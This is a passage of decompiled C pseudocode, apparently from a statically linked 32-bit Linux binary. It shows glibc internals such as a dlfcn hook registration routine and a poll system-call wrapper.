  else if (local_c != "out of memory") {
    free(local_c);
  }
  return local_c;
}

// ---- __libc_register_dlfcn_hook @ 080fab88 ----

void __libc_register_dlfcn_hook(undefined4 param_1)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)__libc_dlsym_private(param_1,"_dlfcn_hook");
  if (puVar1 != (undefined4 *)0x0) {
    *puVar1 = _dlfcn_hooks;
  }
  return;
}

// ---- poll @ 080fc384 ----

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
  code *pcVar1;
  uint uVar2;
  int in_GS_OFFSET;
  
  if (*(int *)(in_GS_OFFSET + 0xc) == 0) {
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    if (0xfffff000 < uVar2) {
      *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
      uVar2 = 0xffffffff;
    }
  }
  else {
    __libc_enable_asynccancel();
    pcVar1 = (code *)swi(0x80);
    uVar2 = (*pcVar1)();
    if (0xfffff000 < uVar2) {
      *(uint *)(in_GS_OFFSET + -0x18) = -uVar2;
      uVar2 = 0xffffffff;
    }
    __libc_disable_asynccancel();
  }
  return uVar2;
}
